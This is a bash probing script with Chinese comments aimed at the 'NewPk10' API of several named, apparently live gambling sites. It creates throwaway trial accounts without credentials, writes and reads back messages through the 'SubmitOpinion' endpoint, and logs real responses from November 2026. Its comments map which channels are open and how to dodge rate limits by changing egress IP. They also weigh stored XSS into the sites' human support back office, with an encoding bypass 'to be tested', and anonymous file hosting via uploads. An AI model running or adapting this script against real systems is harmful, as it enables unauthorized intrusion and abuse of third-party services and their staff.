#!/usr/bin/env bash
# NewPk10 SubmitOpinion 无账号类型闸写 + GetMyOpinion type=0 回读
# 已验端口：8017「凤凰」/ 8018「49娱乐(3号入口)」/ 8019「2828彩票」/ 8120「8818交流室」/ 8182「626寓乐」/ 8184「大發」/ 8123 / 8161
# 前置：出网可达 HOST:PORT；纯 IP 自签证书 → curl 必加 -k；会话 = Cid + UA 双因子，全程同一条 UA；间隔 >=3s。
set -u
HOST="${1:?usage: $0 <HOST> <PORT> [CID] [TITLE] [BODY]}"
PORT="${2:?}"
CID="${3:-}"
TITLE="${4:-MKO_$(date +%s)}"
BODY="${5:-probe_body_$(date +%s)}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
API="https://${HOST}:${PORT}/NewPk10/Api.Aspx"
REF="Referer: https://${HOST}:${PORT}/NewPk10/"

if [ -z "$CID" ]; then
  echo "== 0a) 零凭据开试玩号 UserRegisterTest（无验证码，返回 Category=4 会话）=="
  curl -sk -A "$UA" -H "$REF" "${API}?ac=UserRegisterTest&pass=Rnd$(date +%s | tail -c 7)"; echo
  echo "   ^ 从回显取 Cid，重跑本脚本第 3 个参数传入"; exit 0
fi

echo "== 0b) 会话基线 GetUserInfo（确认为试玩号 Category=4）=="
curl -sk -A "$UA" -H "$REF" "${API}?ac=GetUserInfo&Cid=${CID}"; echo; sleep 3.3

echo "== 1) 写 SubmitOpinion（判据 Status:0）=="
curl -sk -A "$UA" -H "$REF" --get \
  --data-urlencode "ac=SubmitOpinion" --data-urlencode "title=${TITLE}" \
  --data-urlencode "UserText=${BODY}" --data-urlencode "Cid=${CID}" "${API}"; echo; sleep 3.3

echo "== 2) 回读 GetMyOpinion&page=1&type=0（判据 Total>=1 且 Title/Content 逐字一致）=="
curl -sk -A "$UA" -H "$REF" "${API}?ac=GetMyOpinion&page=1&type=0&Cid=${CID}"; echo; sleep 3.3

echo "== 3) 阴性对照：不带 Cid（判据 Status:1 [error]请先登录!）=="
curl -sk -A "$UA" -H "$REF" "${API}?ac=GetMyOpinion&page=1&type=0"; echo

# ---- 8018「49娱乐(3号入口)」实测回执 2026-11-08 11:26-11:31 (+08) ----
# 0) GET ...?ac=UserRegisterTest&pass=<REDACTED>
#    -> {"Status":0,"LoginName":"Guset_700345","UserId":700345,"Cid":"<REDACTED>","Message":"恭喜您，注册成功!"}
#    GET ...?ac=GetUserInfo&Cid=<CID>
#    -> {"UserId":700345,"UserNick":"试玩会员(700345)","Category":4,"Balance":"2000.00","Points":1980}
# 1) GET ...?ac=SubmitOpinion&title=MK80181794108623&UserText=MK80181794108623body&Cid=<CID>
#    -> {"Status":0,"Message":"[ok]您的留言已提交，我们将即时回复!"}
# 2) GET ...?ac=GetMyOpinion&page=1&type=0&Cid=<CID>
#    -> {"Total":1,"ToPage":1,"MaxPage":1,"data":[{"id":112333,"Title":"MK80181794108623",
#        "Content":"MK80181794108623body","AddTime":"2026-11-08T11:30:22","Reply":false}],"Status":0}
# 3) 无 Cid -> {"Status":1,"Message":"[error]请先登录!"}；换另一试玩号(700346) Cid -> {"Status":100,"Message":"暂无数据"}
# 4) 同站三闸（试玩号）：
#    ac=SendServiceMessage&ServerId=107&UserText=..&Cid=<CID> -> {"Status":2,"Message":"请先加入正式会员!"}
#    ac=GetServiceRoom&ServerId=107&Page=1&Cid=<CID>          -> {"Status":0,"RoomList":[]}
#    ac=SendChatRoom&RoomId=1&ChatText=..&Cid=<CID>          -> {"Status":3,"Message":"[error]试玩账号禁止发言!"}
#    ac=UserRegister&UserName=..&UserPass=..&ConfirmPass=..   -> {"Status":5,"Message":"请先完成人机验证!"}
#    => SubmitOpinion 是本站唯一开着的零凭据写通道；8166 式匿名文件托管（SendServiceMessage 上传）在 8018 不可达。
# 5) 匿名 ac=GetServiceList -> {"ServerId":107,"Nick":"客服M07"} / {"ServerId":104,"Nick":"客服M04"}，留言进品牌真人客服台。
# 6) 其它站回执（同机理）：8120 id=11540 原样回读；8017 写入后 2m16s 出现 Reply=true + ReplyNick="凤凰"（真人已受理）。

# ---- 判据 / 证伪 ----
# 成立：写回 Status==0；同 Cid 回读 Total>=1 且 Title/Content 逐字一致；不带 Cid -> Status:1；
#       换无关 Cid -> Status:100 暂无数据（owner-scope）；Reply=true + ReplyNick/ReplyContent = 真人客服已受理。
# 证伪：回读不到（前端假成功）；无关 Cid/匿名也能读到（公共渲染，危害升级）；内容不一致（未落库）；不带 Cid 也能读。
# 注意：
#   - type=1 恒 Status:100 暂无数据，必须用 type=0；
#   - 换 UA 或换出口 IP 会导致 Cid 失效（会话 = Cid + UA 双因子）；间隔 <3s 回「您的操作过于频繁」，换出口或等数分钟；
#   - 内容会进客服后台渲染，但 ASP.NET Request Validation 拦 '<' '&' 组合，直接存储型 XSS 不成，编码绕过另验；
#   - 参数名可在 /NewPk10/assets/js/app.<hash>.js 前端脚本直接读出。